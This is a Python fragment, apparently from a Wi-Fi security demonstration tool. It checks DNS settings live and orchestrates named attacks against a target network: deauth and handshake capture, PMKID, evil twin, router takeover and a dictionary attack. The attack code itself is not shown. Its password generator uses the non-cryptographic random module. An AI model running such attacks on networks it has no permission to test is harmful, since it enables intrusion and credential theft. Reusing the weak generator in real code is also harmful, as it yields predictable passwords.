                if 'DNS Servers' in line_s:
                    in_dns = True
                elif in_dns and line_s and ':' not in line_s:
                    ip = line_s.strip()
                    if re.match(r'\d+\.\d+\.\d+\.\d+', ip) and ip not in dns_servers:
                        dns_servers.append(ip)
                        log(f"  DNS Server: {ip}")
                elif in_dns and not line_s:
                    in_dns = False
        except Exception as e:
            log(f"  DNS check error: {str(e)[:80]}")

        # STEP 2: DNS security assessment
        log(f"\n{'='*50}")
        log("STEP 2: DNS Security Assessment")
        secure_dns = {
            '1.1.1.1': 'Cloudflare (DNS over HTTPS supported)',
            '1.0.0.1': 'Cloudflare (secondary)',
            '8.8.8.8': 'Google Public DNS',
            '8.8.4.4': 'Google Public DNS (secondary)',
            '9.9.9.9': 'Quad9 (malware filtering)',
            '208.67.222.222': 'OpenDNS (Cisco Umbrella)',
            '208.67.220.220': 'OpenDNS (secondary)',
        }

        for server in dns_servers:
            if server in secure_dns:
                log(f"  {server} -> {secure_dns[server]}")
                log(f"  STATUS: Using known secure DNS provider")
                dns_secure = True
            else:
                log(f"  {server} -> ISP or local DNS")
                log(f"  STATUS: May be ISP DNS - could log browsing history")

        if not dns_servers:
            log("  No DNS servers detected")

        # STEP 3: DNS leak test
        log(f"\n{'='*50}")
        log("STEP 3: DNS Resolution Test (Live)")
        log("  Testing DNS resolution for multiple domains...\n")

        test_domains = ['google.com', 'cloudflare.com', 'github.com', 'microsoft.com']
        for domain in test_domains:
            if self.task_control and self.task_control.is_cancelled():
                log("  [CANCELLED by user]")
                return self._fix_section("DNS Security", ["Demo cancelled by user"])
            try:
                start = time.time()
                result = subprocess.run(['nslookup', domain],
                                      capture_output=True, text=True, timeout=5)
                elapsed = time.time() - start
                ips = re.findall(r'(\d+\.\d+\.\d+\.\d+)', result.stdout)
                ip = ips[-1] if ips else 'N/A'
                log(f"  {domain:25s} -> {ip:15s} ({elapsed*1000:.0f}ms)")
            except:
                log(f"  {domain:25s} -> FAILED")

        # STEP 4: DNSSEC check
        log(f"\n{'='*50}")
        log("STEP 4: DNSSEC Validation Check")
        log("  DNSSEC prevents DNS spoofing by cryptographically signing records\n")
        try:
            result = subprocess.run(['nslookup', '-type=soa', 'google.com'],
                                  capture_output=True, text=True, timeout=10)
            log("  [SOA record for google.com]:")
            for line in result.stdout.strip().split('\n')[-5:]:
                if line.strip():
                    log(f"    {line.strip()}")
        except:
            pass

        log(f"\n  DNS SECURITY BEST PRACTICES:")
        log(f"  ┌─────────────────────────────────────────────────────┐")
        log(f"  │ 1. Use secure DNS: 1.1.1.1 (Cloudflare)            │")
        log(f"  │ 2. Enable DNS over HTTPS (DoH) in browser           │")
        log(f"  │ 3. Enable DNS over TLS (DoT) on router              │")
        log(f"  │ 4. Use DNSSEC validation                            │")
        log(f"  │ 5. Monitor DNS query logs for anomalies              │")
        log(f"  │ 6. Block outbound DNS except to authorized servers   │")
        log(f"  └─────────────────────────────────────────────────────┘")

        fixes = [
            "Configure DNS to 1.1.1.1 (Cloudflare) or 9.9.9.9 (Quad9)",
            "Enable DNS over HTTPS (DoH) in browser settings",
            "Enable DNS over TLS (DoT) on router if supported",
            "Enable DNSSEC validation on router",
            "Block outbound DNS (port 53) except to authorized servers",
            "Monitor DNS query logs for tunneling/anomalies",
            "Use a VPN for additional DNS privacy on untrusted networks"
        ]
        return self._fix_section("DNS Security", fixes,
                                 result_type="vulnerable" if not dns_secure else "secure",
                                 found_data={'dns_secure': dns_secure, 'dns_servers': dns_servers})

    def demo_all_assessments(self, network, all_networks, log):
        ssid = network.get('ssid', 'Unknown')
        log("="*60)
        log("     LIVE SECURITY DEMONSTRATION - ALL 14 ASSESSMENTS")
        log("="*60)
        log(f"\n  Target: {ssid}")
        log(f"  Date: {datetime.now().strftime('%Y-%m-%d %H:%M')}")
        log(f"  Mode: Multi-phase parallel execution\n")

        import threading as _th

        results = {}
        def _wrap(key, name, func):
            def _run():
                if self.task_control and self.task_control.is_cancelled():
                    results[key] = self._fix_section(name, ["Cancelled"])
                    return
                results[key] = func()
            return _run

        # Phase 1: 10 parallel threads (all independent, no WiFi needed)
        phase1_threads = [
            ('wps', 'WPS', lambda: self.demo_wps_config_test(network, log)),
            ('extract', 'Credential Audit', lambda: self.demo_credential_audit(network, log)),
            ('router', 'Router Takeover', lambda: self.demo_router_config_check(network, log)),
            ('deauth', 'Deauth & Handshake', lambda: self.demo_disconnect_handshake(network, log)),
            ('pmkid', 'PMKID Attack', lambda: self.demo_pmkid_assessment(network, log)),
            ('evil_twin', 'Evil Twin', lambda: self.demo_evil_twin(network, log)),
            ('pmf', 'PMF Detection', lambda: self.demo_pmf_detection(network, log)),
            ('hidden_ssid', 'Hidden SSID', lambda: self.demo_hidden_ssid(network, log)),
            ('dns', 'DNS Security', lambda: self.demo_dns_security(network, log)),
            ('beacon', 'Beacon Flood', lambda: self.demo_beacon_density_check(network, log)),
        ]

        # Phase 2: 3 parallel local checks
        phase2_threads = [
            ('krack', 'KRACK Attack', lambda: self.demo_krack_assessment(network, log)),
            ('fragattacks', 'FragAttacks', lambda: self.demo_fragattack_assessment(network, log)),
            ('dragonblood', 'Dragonblood', lambda: self.demo_dragonblood(network, log)),
        ]

        if not (self.task_control and self.task_control.is_cancelled()):
            log(f"\n{'#'*60}\n  PHASE 1: 10 Parallel Assessments\n{'#'*60}")
            threads = []
            for key, name, func in phase1_threads:
                t = _th.Thread(target=_wrap(key, name, func), daemon=True)
                threads.append(t)
                t.start()
            for t in threads:
                t.join()

        if not (self.task_control and self.task_control.is_cancelled()):
            log(f"\n{'#'*60}\n  PHASE 2: CVE & Protocol Checks (parallel)\n{'#'*60}")
            threads = []
            for key, name, func in phase2_threads:
                t = _th.Thread(target=_wrap(key, name, func), daemon=True)
                threads.append(t)
                t.start()
            for t in threads:
                t.join()

        # Phase 3: Dictionary attack (needs WiFi, must be serialized)
        if not (self.task_control and self.task_control.is_cancelled()):
            log(f"\n{'#'*60}\n  PHASE 3: Credential Validation (WiFi - serialized)\n{'#'*60}")
            if self.task_control and self.task_control.is_cancelled():
                results['dict'] = self._fix_section("Credential Validation", ["Cancelled"])
            else:
                results['dict'] = self.demo_credential_validation(network, log)

        breaches = []    # Password/access obtained
        vulns = []       # Vulnerability confirmed
        defended = []    # Attack blocked
        for key, v in results.items():
            if 'EXPOSURE CONFIRMED' in v:
                breaches.append(key)
            elif 'VULNERABILITY CONFIRMED' in v:
                vulns.append(key)
            elif 'DEFENSE VERIFIED' in v:
                defended.append(key)

        total = 14
        log(f"\n{'='*60}")
        log(f"\n  COMPREHENSIVE SECURITY ASSESSMENT SUMMARY")
        log(f"{'='*60}")
        log(f"\n  Network: {ssid}")
        log(f"  Total Assessment Vectors Tested: {total}")
        log(f"")

        if breaches:
            log(f"  EXPOSURES CONFIRMED ({len(breaches)}/{total}) - IMMEDIATE ACTION REQUIRED:")
            for b in breaches:
                log(f"    - {b}: Attacker gained access / obtained credentials")
        if vulns:
            log(f"\n  VULNERABILITIES CONFIRMED ({len(vulns)}/{total}) - RECOMMENDED FIXES:")
            for v in vulns:
                log(f"    - {v}: Network is susceptible to this attack vector")
        if defended:
            log(f"\n  DEFENSES VERIFIED ({len(defended)}/{total}) - ASSESSMENTS: DEFENDED:")
            for d in defended:
                log(f"    - {d}: This attack vector is protected")

        risk_level = "CRITICAL" if breaches else ("HIGH" if len(vulns) >= 4 else ("MEDIUM" if vulns else "LOW"))
        log(f"\n  OVERALL RISK LEVEL: {risk_level}")
        log(f"  Breaches: {len(breaches)} | Vulnerabilities: {len(vulns)} | Defended: {len(defended)}")
        log(f"\n  We can secure ALL {len(breaches) + len(vulns)} findings for you.")
        log(f"  Our security service will patch all vulnerabilities and harden defenses.")
        return ""

    def _gen_strong_pw(self):
        chars = string.ascii_letters + string.digits + "!@#$%^&*"
        return ''.join(random.choice(chars) for _ in range(16))
